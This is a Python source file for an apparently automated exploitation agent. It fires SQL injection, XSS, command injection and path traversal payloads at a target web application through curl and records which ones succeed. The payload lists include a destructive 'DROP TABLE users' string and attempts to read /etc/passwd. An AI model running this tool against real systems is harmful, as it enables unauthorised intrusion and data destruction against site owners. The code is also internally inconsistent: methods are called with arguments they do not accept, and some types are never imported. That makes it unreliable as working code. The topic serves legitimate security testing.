"""
ProtocolMutator - Active Exploitation Agent
Specialized in attempting to exploit discovered vulnerabilities
"""

import asyncio
import logging
import re
import subprocess
import base64
import urllib.parse
import time
from typing import Dict, List, Optional, Any, Tuple

from .base import BugHuntingAgent, AgentConfig
from ..schemas.enhanced_slo import (
    EnhancedNodeType, CognitiveMode, EnhancedSLO, 
    EnhancedSLOCollection, SLOTurn, ReasoningTrace, 
    EvidenceReference, IntegrationPoint, ScopeContext
)
from ..schemas.slo import (
    Asset, SessionContext, Finding, Persona, SafetyRiskLevel, KineticIntent,
    Vulnerability, VulnerabilityType, Severity
)


class ProtocolMutator(BugHuntingAgent):
    """Agent specialized in active exploitation and proof-of-concept development"""
    
    def __init__(self):
        config = AgentConfig(
            name="protocol_mutator",
            version="1.0.0",
            timeout_seconds=1800,  # Extended timeout for exploitation attempts
            safety_level=SafetyRiskLevel.HIGH,  # Higher safety level for exploitation
            require_justification=True,
            auto_approve_low_risk=False
        )
        super().__init__(config)
        
        # Exploitation techniques and payloads
        self.exploitation_techniques = {
            "sql_injection": {
                "payloads": [
                    "' OR '1'='1",
                    "'; DROP TABLE users; --",
                    "' UNION SELECT NULL,NULL,NULL--",
                    "1' AND (SELECT COUNT(*) FROM users)>0--",
                    "' AND ASCII(SUBSTRING((SELECT password FROM users LIMIT 1),1,1))>64--"
                ],
                "detection_patterns": [
                    "SQL syntax error",
                    "mysql_fetch_array",
                    "PostgreSQL error",
                    "ORA-00942",
                    "Microsoft OLE DB Provider"
                ]
            },
            "xss": {
                "payloads": [
                    "<script>alert('XSS')</script>",
                    "\"><script>alert('XSS')</script>",
                    "javascript:alert('XSS')",
                    "<img src=x onerror=alert('XSS')>",
                    "<svg onload=alert('XSS')>"
                ],
                "detection_patterns": [
                    "<script>alert('XSS')</script>",
                    "javascript:alert",
                    "onerror=alert"
                ]
            },
            "command_injection": {
                "payloads": [
                    "; whoami",
                    "&& whoami",
                    "| whoami",
                    "`whoami`",
                    "$(whoami)"
                ],
                "detection_patterns": [
                    "www-data",
                    "root",
                    "nobody",
                    "/bin/bash"
                ]
            },
            "path_traversal": {
                "payloads": [
                    "../../../etc/passwd",
                    "..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",
                    "....//....//....//etc/passwd",
                    "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd"
                ],
                "detection_patterns": [
                    "root:x:",
                    "daemon:x:",
                    "# Copyright (c)",
                    "127.0.0.1"
                ]
            }
        }
        
        self.exploitation_attempts = []
        self.successful_exploits = []
        self.proof_of_concepts = []
        
    async def _execute_analysis(self, target: str, scope: List[str]) -> List[EnhancedSLO]:
        """Execute active exploitation attempts with elite cognitive framework"""
        
        enhanced_slos = []
        reasoning_trace = ReasoningTrace(
            session_id=f"violation_{target}_{int(time.time())}",
            reasoning_depth=0
        )
        
        try:
            # Create scope context for elite framework
            scope_context = ScopeContext(
                target=target,
                scope=scope,
                constraints=["violation_detection", "controlled_exploitation"]
            )
            
            # Step 1: Identify exploitation opportunities (OPPORTUNITY_RECOGNITION mode)
            opportunities_slo = await self._identify_exploitation_opportunities(target, scope_context)
            enhanced_slos.append(opportunities_slo)
            reasoning_trace.add_turn(opportunities_slo.turn)
            
            # Step 2: Attempt SQL injection exploitation (VIOLATION_DETECTION mode)
            sql_slo = await self._attempt_sql_injection(target, scope_context)
            enhanced_slos.append(sql_slo)
            reasoning_trace.add_turn(sql_slo.turn)
            
            # Step 3: Attempt XSS exploitation (VIOLATION_DETECTION mode)
            xss_slo = await self._attempt_xss_exploitation(target, scope_context)
            enhanced_slos.append(xss_slo)
            reasoning_trace.add_turn(xss_slo.turn)
            
            # Step 4: Attempt command injection (VIOLATION_DETECTION mode)
            cmd_slo = await self._attempt_command_injection(target, scope_context)
            enhanced_slos.append(cmd_slo)
            reasoning_trace.add_turn(cmd_slo.turn)
            
            # Step 5: Attempt path traversal (VIOLATION_DETECTION mode)
            path_slo = await self._attempt_path_traversal(target, scope_context)
            enhanced_slos.append(path_slo)
            reasoning_trace.add_turn(path_slo.turn)
            
            # Step 6: Generate proof-of-concepts (EXPLANATION_SYNTHESIS mode)
            poc_slos = await self._generate_proof_of_concepts(target, reasoning_trace, scope_context)
            enhanced_slos.extend(poc_slos)
            for slo in poc_slos:
                reasoning_trace.add_turn(slo.turn)
            
            return enhanced_slos
            
        except Exception as e:
            self.logger.error(f"Exploitation attempts failed: {e}")
            error_slo = await self._create_enhanced_slo(
                turn=SLOTurn(
                    turn_id=f"error_{int(time.time())}",
                    reasoning_trace="Violation detection failed",
                    timestamp=time.time()
                ),
                node_type=EnhancedNodeType.FAILURE_NODE,
                primary_mode=CognitiveMode.REASONING_QUALITY_ASSESSMENT,
                label="Exploitation Attempts Failed",
                description=f"Exploitation attempts failed for {target}: {str(e)}",
                confidence=1.0,
                evidence_content=str(e),
                intent_action="error_exploitation",
                scope_context=scope_context,
                reasoning_trace=reasoning_trace
            )
            enhanced_slos.append(error_slo)
            return enhanced_slos
    
    async def _identify_exploitation_opportunities(self, target: str) -> List[StandardizedLogicObject]:
        """Identify exploitation opportunities from previous analysis"""
        slos = []
        
        try:
            evidence = []
            opportunities = []
            
            # Analyze previous SLOs for potential vulnerabilities
            if self.slo_collection:
                for slo in self.slo_collection.slo_map.values():
                    # Look for hypotheses about vulnerabilities
                    if slo.node.type == NodeType.HYPOTHESIS:
                        label_lower = slo.node.label.lower()
                        description_lower = slo.node.description.lower()
                        
                        # Check for vulnerability indicators
                        if any(keyword in label_lower for keyword in ["injection", "bypass", "vulnerability"]):
                            opportunities.append({
                                "type": "hypothesis",
                                "description": slo.node.description,
                                "confidence": slo.node.confidence,
                                "evidence": slo.node.evidence
                            })
            
            # Identify web application opportunities
            if target.startswith(('http://', 'https://')):
                evidence.append("Target is a web application")
                evidence.append("Web-specific exploitation techniques applicable")
                
                # Check for common web vulnerability patterns
                url_opportunities = await self._identify_web_vulnerabilities(target)
                opportunities.extend(url_opportunities)
            
            if opportunities:
                evidence.append(f"Identified {len(opportunities)} exploitation opportunities")
                
                # Show top opportunities
                for opp in opportunities[:5]:
                    evidence.append(f"• {opp['description'][:100]}...")
                
                if len(opportunities) > 5:
                    evidence.append(f"... and {len(opportunities) - 5} more")
                
                slos.append(await self._create_slo(
                    node_type=NodeType.HYPOTHESIS,
                    label=f"Exploitation Opportunities - {target}",
                    description=f"Identified {len(opportunities)} potential exploitation opportunities",
                    content=f"Exploitation opportunities for {target}:\n\n" + 
                           "\n".join([f"• {opp['description']}" for opp in opportunities]),
                    confidence=0.7,
                    evidence=evidence,
                    intent_action="identify_opportunities",
                    intent_tools=["vulnerability_analysis", "exploitation_planning"]
                ))
            else:
                slos.append(await self._create_slo(
                    node_type=NodeType.RESULT,
                    label=f"No Exploitation Opportunities - {target}",
                    description="No clear exploitation opportunities identified",
                    confidence=0.8,
                    evidence=["No vulnerability indicators found in previous analysis"],
                    intent_action="identify_opportunities"
                ))
        
        except Exception as e:
            slos.append(await self._create_slo(
                node_type=NodeType.RESULT,
                label=f"Opportunity Identification Failed - {target}",
                description=f"Failed to identify exploitation opportunities: {str(e)}",
                confidence=1.0,
                evidence=[str(e)],
                intent_action="identify_opportunities"
            ))
        
        return slos
    
    async def _attempt_sql_injection(self, target: str) -> List[StandardizedLogicObject]:
        """Attempt SQL injection exploitation"""
        slos = []
        
        try:
            evidence = []
            sql_attempts = []
            vulnerabilities_found = []
            
            # Get SQL injection payloads
            sql_payloads = self.exploitation_techniques["sql_injection"]["payloads"]
            detection_patterns = self.exploitation_techniques["sql_injection"]["detection_patterns"]
            
            # Identify potential injection points
            injection_points = await self._identify_sql_injection_points(target)
            
            if not injection_points:
                slos.append(await self._create_slo(
                    node_type=NodeType.RESULT,
                    label=f"No SQL Injection Points - {target}",
                    description="No potential SQL injection points identified",
                    confidence=0.8,
                    evidence=["No parameter-based endpoints found"],
                    intent_action="sql_injection_attempt"
                ))
                return slos
            
            # Attempt SQL injection on each point
            for point in injection_points[:5]:  # Limit to 5 points for safety
                for payload in sql_payloads[:3]:  # Limit to 3 payloads per point
                    
                    attempt_result = await self._test_sql_injection_payload(target, point, payload)
                    sql_attempts.append(attempt_result)
                    
                    if attempt_result["successful"]:
                        vulnerabilities_found.append(attempt_result)
                        evidence.append(f"SQL Injection successful at {point['url']}")
                        evidence.append(f"Payload: {payload}")
                        evidence.append(f"Response: {attempt_result['response'][:100]}...")
            
            # Store attempts
            self.exploitation_attempts.extend(sql_attempts)
            
            if vulnerabilities_found:
                slos.append(await self._create_slo(
                    node_type=NodeType.RESULT,
                    label=f"SQL Injection Vulnerabilities Found - {target}",
                    description=f"Successfully exploited {len(vulnerabilities_found)} SQL injection vulnerabilities",
                    content=f"SQL Injection Results for {target}:\n\n" +
                           "\n".join([f"• {v['url']}: {v['payload']}" for v in vulnerabilities_found]),
                    confidence=0.9,
                    evidence=evidence,
                    intent_action="sql_injection_attempt",
                    intent_tools=["sql_injection", "payload_testing"]
                ))
            else:
                evidence.append(f"Tested {len(sql_attempts)} SQL injection attempts")
                evidence.append("No successful SQL injection vulnerabilities found")
                
                slos.append(await self._create_slo(
                    node_type=NodeType.RESULT,
                    label=f"No SQL Injection Vulnerabilities - {target}",
                    description=f"No SQL injection vulnerabilities found after {len(sql_attempts)} attempts",
                    confidence=0.7,
                    evidence=evidence,
                    intent_action="sql_injection_attempt"
                ))
        
        except Exception as e:
            slos.append(await self._create_slo(
                node_type=NodeType.RESULT,
                label=f"SQL Injection Testing Failed - {target}",
                description=f"SQL injection testing failed: {str(e)}",
                confidence=1.0,
                evidence=[str(e)],
                intent_action="sql_injection_attempt"
            ))
        
        return slos
    
    async def _attempt_xss_exploitation(self, target: str) -> List[StandardizedLogicObject]:
        """Attempt XSS exploitation"""
        slos = []
        
        try:
            evidence = []
            xss_attempts = []
            vulnerabilities_found = []
            
            # Get XSS payloads
            xss_payloads = self.exploitation_techniques["xss"]["payloads"]
            
            # Identify potential XSS points
            xss_points = await self._identify_xss_points(target)
            
            if not xss_points:
                slos.append(await self._create_slo(
                    node_type=NodeType.RESULT,
                    label=f"No XSS Points - {target}",
                    description="No potential XSS injection points identified",
                    confidence=0.8,
                    evidence=["No form fields or parameters found"],
                    intent_action="xss_attempt"
                ))
                return slos
            
            # Attempt XSS on each point
            for point in xss_points[:5]:  # Limit to 5 points
                for payload in xss_payloads[:2]:  # Limit to 2 payloads per point
                    
                    attempt_result = await self._test_xss_payload(target, point, payload)
                    xss_attempts.append(attempt_result)
                    
                    if attempt_result["successful"]:
                        vulnerabilities_found.append(attempt_result)
                        evidence.append(f"XSS successful at {point['url']}")
                        evidence.append(f"Payload: {payload}")
            
            # Store attempts
            self.exploitation_attempts.extend(xss_attempts)
            
            if vulnerabilities_found:
                slos.append(await self._create_slo(
                    node_type=NodeType.RESULT,
                    label=f"XSS Vulnerabilities Found - {target}",
                    description=f"Successfully exploited {len(vulnerabilities_found)} XSS vulnerabilities",
                    content=f"XSS Results for {target}:\n\n" +
                           "\n".join([f"• {v['url']}: {v['payload']}" for v in vulnerabilities_found]),
                    confidence=0.9,
                    evidence=evidence,
                    intent_action="xss_attempt",
                    intent_tools=["xss_testing", "reflected_payload"]
                ))
            else:
                evidence.append(f"Tested {len(xss_attempts)} XSS attempts")
                evidence.append("No successful XSS vulnerabilities found")
                
                slos.append(await self._create_slo(
                    node_type=NodeType.RESULT,
                    label=f"No XSS Vulnerabilities - {target}",
                    description=f"No XSS vulnerabilities found after {len(xss_attempts)} attempts",
                    confidence=0.7,
                    evidence=evidence,
                    intent_action="xss_attempt"
                ))
        
        except Exception as e:
            slos.append(await self._create_slo(
                node_type=NodeType.RESULT,
                label=f"XSS Testing Failed - {target}",
                description=f"XSS testing failed: {str(e)}",
                confidence=1.0,
                evidence=[str(e)],
                intent_action="xss_attempt"
            ))
        
        return slos
    
    async def _attempt_command_injection(self, target: str) -> List[StandardizedLogicObject]:
        """Attempt command injection exploitation"""
        slos = []
        
        try:
            evidence = []
            cmd_attempts = []
            vulnerabilities_found = []
            
            # Get command injection payloads
            cmd_payloads = self.exploitation_techniques["command_injection"]["payloads"]
            
            # Identify potential command injection points
            cmd_points = await self._identify_command_injection_points(target)
            
            if not cmd_points:
                slos.append(await self._create_slo(
                    node_type=NodeType.RESULT,
                    label=f"No Command Injection Points - {target}",
                    description="No potential command injection points identified",
                    confidence=0.8,
                    evidence=["No system command execution points found"],
                    intent_action="command_injection_attempt"
                ))
                return slos
            
            # Attempt command injection on each point
            for point in cmd_points[:3]:  # Limit to 3 points
                for payload in cmd_payloads[:2]:  # Limit to 2 payloads per point
                    
                    attempt_result = await self._test_command_injection_payload(target, point, payload)
                    cmd_attempts.append(attempt_result)
                    
                    if attempt_result["successful"]:
                        vulnerabilities_found.append(attempt_result)
                        evidence.append(f"Command injection successful at {point['url']}")
                        evidence.append(f"Payload: {payload}")
            
            # Store attempts
            self.exploitation_attempts.extend(cmd_attempts)
            
            if vulnerabilities_found:
                slos.append(await self._create_slo(
                    node_type=NodeType.RESULT,
                    label=f"Command Injection Vulnerabilities Found - {target}",
                    description=f"Successfully exploited {len(vulnerabilities_found)} command injection vulnerabilities",
                    confidence=0.9,
                    evidence=evidence,
                    intent_action="command_injection_attempt",
                    intent_tools=["command_injection", "os_command_execution"]
                ))
            else:
                evidence.append(f"Tested {len(cmd_attempts)} command injection attempts")
                evidence.append("No successful command injection vulnerabilities found")
                
                slos.append(await self._create_slo(
                    node_type=NodeType.RESULT,
                    label=f"No Command Injection Vulnerabilities - {target}",
                    description=f"No command injection vulnerabilities found after {len(cmd_attempts)} attempts",
                    confidence=0.7,
                    evidence=evidence,
                    intent_action="command_injection_attempt"
                ))
        
        except Exception as e:
            slos.append(await self._create_slo(
                node_type=NodeType.RESULT,
                label=f"Command Injection Testing Failed - {target}",
                description=f"Command injection testing failed: {str(e)}",
                confidence=1.0,
                evidence=[str(e)],
                intent_action="command_injection_attempt"
            ))
        
        return slos
    
    async def _attempt_path_traversal(self, target: str) -> List[StandardizedLogicObject]:
        """Attempt path traversal exploitation"""
        slos = []
        
        try:
            evidence = []
            path_attempts = []
            vulnerabilities_found = []
            
            # Get path traversal payloads
            path_payloads = self.exploitation_techniques["path_traversal"]["payloads"]
            
            # Identify potential path traversal points
            path_points = await self._identify_path_traversal_points(target)
            
            if not path_points:
                slos.append(await self._create_slo(
                    node_type=NodeType.RESULT,
                    label=f"No Path Traversal Points - {target}",
                    description="No potential path traversal points identified",
                    confidence=0.8,
                    evidence=["No file path parameters found"],
                    intent_action="path_traversal_attempt"
                ))
                return slos
            
            # Attempt path traversal on each point
            for point in path_points[:3]:  # Limit to 3 points
                for payload in path_payloads[:2]:  # Limit to 2 payloads per point
                    
                    attempt_result = await self._test_path_traversal_payload(target, point, payload)
                    path_attempts.append(attempt_result)
                    
                    if attempt_result["successful"]:
                        vulnerabilities_found.append(attempt_result)
                        evidence.append(f"Path traversal successful at {point['url']}")
                        evidence.append(f"Payload: {payload}")
            
            # Store attempts
            self.exploitation_attempts.extend(path_attempts)
            
            if vulnerabilities_found:
                slos.append(await self._create_slo(
                    node_type=NodeType.RESULT,
                    label=f"Path Traversal Vulnerabilities Found - {target}",
                    description=f"Successfully exploited {len(vulnerabilities_found)} path traversal vulnerabilities",
                    confidence=0.9,
                    evidence=evidence,
                    intent_action="path_traversal_attempt",
                    intent_tools=["path_traversal", "file_inclusion"]
                ))
            else:
                evidence.append(f"Tested {len(path_attempts)} path traversal attempts")
                evidence.append("No successful path traversal vulnerabilities found")
                
                slos.append(await self._create_slo(
                    node_type=NodeType.RESULT,
                    label=f"No Path Traversal Vulnerabilities - {target}",
                    description=f"No path traversal vulnerabilities found after {len(path_attempts)} attempts",
                    confidence=0.7,
                    evidence=evidence,
                    intent_action="path_traversal_attempt"
                ))
        
        except Exception as e:
            slos.append(await self._create_slo(
                node_type=NodeType.RESULT,
                label=f"Path Traversal Testing Failed - {target}",
                description=f"Path traversal testing failed: {str(e)}",
                confidence=1.0,
                evidence=[str(e)],
                intent_action="path_traversal_attempt"
            ))
        
        return slos
    
    async def _generate_proof_of_concepts(self, target: str) -> List[StandardizedLogicObject]:
        """Generate proof-of-concepts for successful exploits"""
        slos = []
        
        try:
            # Get successful exploits from all attempts
            successful_exploits = [attempt for attempt in self.exploitation_attempts if attempt.get("successful")]
            
            if not successful_exploits:
                slos.append(await self._create_slo(
                    node_type=NodeType.RESULT,
                    label="No Successful Exploits",
                    description="No successful exploits to generate proof-of-concepts for",
                    confidence=0.9,
                    evidence=["No successful exploitation attempts"],
                    intent_action="generate_poc"
                ))
                return slos
            
            evidence = []
            proof_of_concepts = []
            
            # Generate PoC for each successful exploit
            for exploit in successful_exploits:
                poc = await self._generate_single_poc(exploit)
                proof_of_concepts.append(poc)
                
                evidence.append(f"Generated PoC for {exploit['type']} at {exploit['url']}")
                evidence.append(f"Payload: {exploit['payload']}")
            
            # Store PoCs
            self.proof_of_concepts = proof_of_concepts
            
            # Generate summary PoC
            poc_summary = f"PROOF OF CONCEPTS - {target}\n" + "="*40 + "\n\n"
            for i, poc in enumerate(proof_of_concepts, 1):
                poc_summary += f"{i}. {poc['vulnerability_type'].upper()}\n"
                poc_summary += f"   Location: {poc['location']}\n"
                poc_summary += f"   Payload: {poc['payload']}\n"
                poc_summary += f"   Expected Result: {poc['expected_result']}\n"
                poc_summary += f"   Risk: {poc['risk_level']}\n"
                poc_summary += f"   Remediation: {poc['remediation']}\n\n"
            
            slos.append(await self._create_slo(
                node_type=NodeType.CONCLUSION,
                label=f"Proof of Concepts Generated - {target}",
                description=f"Generated {len(proof_of_concepts)} proof-of-concepts for successful exploits",
                content=poc_summary,
                confidence=0.9,
                evidence=evidence,
                intent_action="generate_poc",
                intent_tools=["poc_generation", "exploitation_summary"]
            ))
        
        except Exception as e:
            slos.append(await self._create_slo(
                node_type=NodeType.RESULT,
                label="PoC Generation Failed",
                description=f"Failed to generate proof-of-concepts: {str(e)}",
                confidence=1.0,
                evidence=[str(e)],
                intent_action="generate_poc"
            ))
        
        return slos
    
    # Helper methods for vulnerability identification and testing
    
    async def _identify_web_vulnerabilities(self, target: str) -> List[Dict[str, Any]]:
        """Identify potential web application vulnerabilities"""
        vulnerabilities = []
        
        try:
            # Check for common vulnerable endpoints
            vulnerable_patterns = [
                "/login", "/admin", "/api/", "/search", "/contact",
                "/feedback", "/upload", "/profile", "/settings"
            ]
            
            for pattern in vulnerable_patterns:
                test_url = f"{target.rstrip('/')}{pattern}"
                
                # Check if endpoint exists
                if await self._endpoint_exists(test_url):
                    vulnerabilities.append({
                        "type": "web_endpoint",
                        "url": test_url,
                        "pattern": pattern,
                        "description": f"Potential vulnerability at {pattern}"
                    })
        
        except Exception as e:
            self.logger.warning(f"Web vulnerability identification failed: {e}")
        
        return vulnerabilities
    
    async def _identify_sql_injection_points(self, target: str) -> List[Dict[str, Any]]:
        """Identify potential SQL injection points"""
        injection_points = []
        
        try:
            # Common parameter patterns that might be vulnerable
            param_patterns = [
                "/search?q=", "/login?user=", "/profile?id=",
                "/api/users?filter=", "/api/data?query=",
                "/contact?message=", "/feedback?comment="
            ]
            
            for pattern in param_patterns:
                test_url = f"{target.rstrip('/')}{pattern}test"
                
                if await self._endpoint_exists(test_url):
                    injection_points.append({
                        "url": test_url,
                        "parameter": pattern.split('=')[0].split('?')[1] if '?' in pattern else "param",
                        "type": "url_parameter"
                    })
        
        except Exception as e:
            self.logger.warning(f"SQL injection point identification failed: {e}")
        
        return injection_points
    
    async def _identify_xss_points(self, target: str) -> List[Dict[str, Any]]:
        """Identify potential XSS points"""
        xss_points = []
        
        try:
            # Similar to SQL injection points but focusing on reflected parameters
            param_patterns = [
                "/search?q=", "/contact?message=", "/feedback?comment=",
                "/profile?bio=", "/settings?preference="
            ]
            
            for pattern in param_patterns:
                test_url = f"{target.rstrip('/')}{pattern}test"
                
                if await self._endpoint_exists(test_url):
                    xss_points.append({
                        "url": test_url,
                        "parameter": pattern.split('=')[0].split('?')[1] if '?' in pattern else "param",
                        "type": "reflected_parameter"
                    })
        
        except Exception as e:
            self.logger.warning(f"XSS point identification failed: {e}")
        
        return xss_points
    
    async def _identify_command_injection_points(self, target: str) -> List[Dict[str, Any]]:
        """Identify potential command injection points"""
        cmd_points = []
        
        try:
            # Points that might execute system commands
            cmd_patterns = [
                "/ping?host=", "/nslookup?domain=", "/traceroute?target=",
                "/convert?format=", "/process?command="
            ]
            
            for pattern in cmd_patterns:
                test_url = f"{target.rstrip('/')}{pattern}localhost"
                
                if await self._endpoint_exists(test_url):
                    cmd_points.append({
                        "url": test_url,
                        "parameter": pattern.split('=')[0].split('?')[1] if '?' in pattern else "param",
                        "type": "system_command"
                    })
        
        except Exception as e:
            self.logger.warning(f"Command injection point identification failed: {e}")
        
        return cmd_points
    
    async def _identify_path_traversal_points(self, target: str) -> List[Dict[str, Any]]:
        """Identify potential path traversal points"""
        path_points = []
        
        try:
            # File-related parameters that might be vulnerable
            path_patterns = [
                "/download?file=", "/view?document=", "/include?page=",
                "/api/files?path=", "/static?resource="
            ]
            
            for pattern in path_patterns:
                test_url = f"{target.rstrip('/')}{pattern}test.txt"
                
                if await self._endpoint_exists(test_url):
                    path_points.append({
                        "url": test_url,
                        "parameter": pattern.split('=')[0].split('?')[1] if '?' in pattern else "param",
                        "type": "file_path"
                    })
        
        except Exception as e:
            self.logger.warning(f"Path traversal point identification failed: {e}")
        
        return path_points
    
    async def _test_sql_injection_payload(self, target: str, point: Dict[str, Any], payload: str) -> Dict[str, Any]:
        """Test SQL injection payload"""
        try:
            # URL encode the payload
            encoded_payload = urllib.parse.quote(payload)
            test_url = point["url"] + encoded_payload
            
            # Make request
            process = await asyncio.create_subprocess_exec(
                "curl", "-s", "-m", "10", test_url,
                stdout=asyncio.subprocess.PIPE,
                stderr=asyncio.subprocess.PIPE
            )
            stdout, stderr = await process.communicate()
            
            response = stdout.decode().lower()
            
            # Check for SQL error patterns
            detection_patterns = self.exploitation_techniques["sql_injection"]["detection_patterns"]
            successful = any(pattern.lower() in response for pattern in detection_patterns)
            
            return {
                "type": "sql_injection",
                "url": point["url"],
                "payload": payload,
                "successful": successful,
                "response": response[:200],
                "evidence": f"SQL error detected: {any(pattern.lower() in response for pattern in detection_patterns)}"
            }
            
        except Exception as e:
            return {
                "type": "sql_injection",
                "url": point["url"],
                "payload": payload,
                "successful": False,
                "response": "",
                "evidence": f"Test failed: {str(e)}"
            }
    
    async def _test_xss_payload(self, target: str, point: Dict[str, Any], payload: str) -> Dict[str, Any]:
        """Test XSS payload"""
        try:
            # URL encode special characters
            encoded_payload = payload.replace("<", "%3C").replace(">", "%3E").replace("\"", "%22")
            test_url = point["url"] + encoded_payload
            
            # Make request
            process = await asyncio.create_subprocess_exec(
                "curl", "-s", "-m", "10", test_url,
                stdout=asyncio.subprocess.PIPE,
                stderr=asyncio.subprocess.PIPE
            )
            stdout, stderr = await process.communicate()
            
            response = stdout.decode()
            
            # Check if payload is reflected
            successful = payload in response or encoded_payload in response
            
            return {
                "type": "xss",
                "url": point["url"],
                "payload": payload,
                "successful": successful,
                "response": response[:200],
                "evidence": f"Payload reflected: {successful}"
            }
            
        except Exception as e:
            return {
                "type": "xss",
                "url": point["url"],
                "payload": payload,
                "successful": False,
                "response": "",
                "evidence": f"Test failed: {str(e)}"
            }
    
    async def _test_command_injection_payload(self, target: str, point: Dict[str, Any], payload: str) -> Dict[str, Any]:
        """Test command injection payload"""
        try:
            # URL encode the payload
            encoded_payload = urllib.parse.quote(payload)
            test_url = point["url"] + encoded_payload
            
            # Make request
            process = await asyncio.create_subprocess_exec(
                "curl", "-s", "-m", "10", test_url,
                stdout=asyncio.subprocess.PIPE,
                stderr=asyncio.subprocess.PIPE
            )
            stdout, stderr = await process.communicate()
            
            response = stdout.decode().lower()
            
            # Check for command execution indicators
            detection_patterns = ["www-data", "root", "nobody", "/bin/bash"]
            successful = any(pattern.lower() in response for pattern in detection_patterns)
            
            return {
                "type": "command_injection",
                "url": point["url"],
                "payload": payload,
                "successful": successful,
                "response": response[:200],
                "evidence": f"Command execution detected: {successful}"
            }
            
        except Exception as e:
            return {
                "type": "command_injection",
                "url": point["url"],
                "payload": payload,
                "successful": False,
                "response": "",
                "evidence": f"Test failed: {str(e)}"
            }
    
    async def _test_path_traversal_payload(self, target: str, point: Dict[str, Any], payload: str) -> Dict[str, Any]:
        """Test path traversal payload"""
        try:
            # URL encode the payload
            encoded_payload = urllib.parse.quote(payload)
            test_url = point["url"] + encoded_payload
            
            # Make request
            process = await asyncio.create_subprocess_exec(
                "curl", "-s", "-m", "10", test_url,
                stdout=asyncio.subprocess.PIPE,
                stderr=asyncio.subprocess.PIPE
            )
            stdout, stderr = await process.communicate()
            
            response = stdout.decode().lower()
            
            # Check for file content patterns
            detection_patterns = ["root:x:", "daemon:x:", "# Copyright (c)", "127.0.0.1"]
            successful = any(pattern.lower() in response for pattern in detection_patterns)
            
            return {
                "type": "path_traversal",
                "url": point["url"],
                "payload": payload,
                "successful": successful,
                "response": response[:200],
                "evidence": f"File content detected: {successful}"
            }
            
        except Exception as e:
            return {
                "type": "path_traversal",
                "url": point["url"],
                "payload": payload,
                "successful": False,
                "response": "",
                "evidence": f"Test failed: {str(e)}"
            }
    
    async def _generate_single_poc(self, exploit: Dict[str, Any]) -> Dict[str, Any]:
        """Generate a single proof-of-concept"""
        
        # Map exploit types to vulnerability types
        vuln_type_mapping = {
            "sql_injection": VulnerabilityType.SQL_INJECTION,
            "xss": VulnerabilityType.XSS,
            "command_injection": VulnerabilityType.COMMAND_INJECTION,
            "path_traversal": VulnerabilityType.DIRECTORY_TRAVERSAL
        }
        
        vulnerability_type = vuln_type_mapping.get(exploit["type"], VulnerabilityType.SQL_INJECTION)
        
        # Determine risk level based on exploit type
        risk_mapping = {
            "sql_injection": Severity.HIGH,
            "xss": Severity.MEDIUM,
            "command_injection": Severity.CRITICAL,
            "path_traversal": Severity.HIGH
        }
        
        risk_level = risk_mapping.get(exploit["type"], Severity.MEDIUM)
        
        # Generate remediation advice
        remediation_mapping = {
            "sql_injection": "Use parameterized queries and input validation",
            "xss": "Implement proper output encoding and Content Security Policy",
            "command_injection": "Avoid system calls and use safe APIs",
            "path_traversal": "Validate file paths and use whitelisting"
        }
        
        remediation = remediation_mapping.get(exploit["type"], "Implement proper input validation")
        
        return {
            "vulnerability_type": vulnerability_type,
            "location": exploit["url"],
            "payload": exploit["payload"],
            "expected_result": exploit["evidence"],
            "risk_level": risk_level,
            "remediation": remediation
        }
    
    async def _endpoint_exists(self, url: str) -> bool:
        """Check if an endpoint exists"""
        try:
            process = await asyncio.create_subprocess_exec(
                "curl", "-I", "-s", "-m", "5", url,
                stdout=asyncio.subprocess.PIPE,
                stderr=asyncio.subprocess.PIPE
            )
            stdout, stderr = await process.communicate()
            return process.returncode == 0
        except Exception:
            return False
    
    # Enhanced SLO Creation Helper Methods
    
    async def _create_enhanced_slo(
        self,
        turn: SLOTurn,
        node_type: EnhancedNodeType,
        primary_mode: CognitiveMode,
        label: str,
        description: str,
        content: str = "",
        evidence: List[EvidenceReference] = None,
        confidence: float = 0.8,
        reasoning_quality: float = 0.8,
        intent: KineticIntent = KineticIntent.OBSERVE,
        safety_assessment: SafetyRiskLevel = SafetyRiskLevel.LOW,
        session_id: str = "",
        supporting_modes: List[CognitiveMode] = None,
        integrates_with: List[IntegrationPoint] = None,
        derived_from: List[str] = None,
        leads_to: List[str] = None,
        status: str = "ACTIVE",
        validation_status: str = "PENDING",
        escalation_required: bool = False,
        analysis_depth: int = 0,
        cognitive_load: float = 0.5,
        novelty_score: float = 0.5,
        evidence_content: str = "",
        intent_action: str = "",
        scope_context: ScopeContext = None,
        reasoning_trace: ReasoningTrace = None
    ) -> EnhancedSLO:
        """Create an enhanced SLO with full cognitive framework support"""
        
        # Create reasoning trace if not provided
        if not reasoning_trace:
            reasoning_trace = ReasoningTrace(
                session_id=session_id or f"violation_{int(time.time())}",
                reasoning_depth=0
            )
        
        # Create reasoning trace if turn doesn't have one
        if not turn.reasoning_trace:
            turn.reasoning_trace = f"Enhanced violation detection reasoning: {label}"
        
        # Create evidence reference if content provided
        if evidence_content and not evidence:
            evidence = [EvidenceReference(
                source_type="violation_detection",
                source_id=f"violation_{label}_{int(time.time())}",
                evidence_content=evidence_content,
                confidence=confidence,
                collection_method="controlled_exploitation"
            )]
        
        # Create the enhanced SLO
        slo = EnhancedSLO(
            session_id=session_id or f"violation_{int(time.time())}",
            turn=turn,
            node_type=node_type,
            primary_mode=primary_mode,
            supporting_modes=supporting_modes or [],
            label=label,
            description=description,
            content=content,
            evidence=evidence or [],
            confidence=confidence,
            reasoning_quality=reasoning_quality,
            intent=intent,
            safety_assessment=safety_assessment,
            integrates_with=integrates_with or [],
            derived_from=derived_from or [],
            leads_to=leads_to or [],
            status=status,
            validation_status=validation_status,
            escalation_required=escalation_required,
            analysis_depth=analysis_depth,
            cognitive_load=cognitive_load,
            novelty_score=novelty_score
        )
        
        return slo

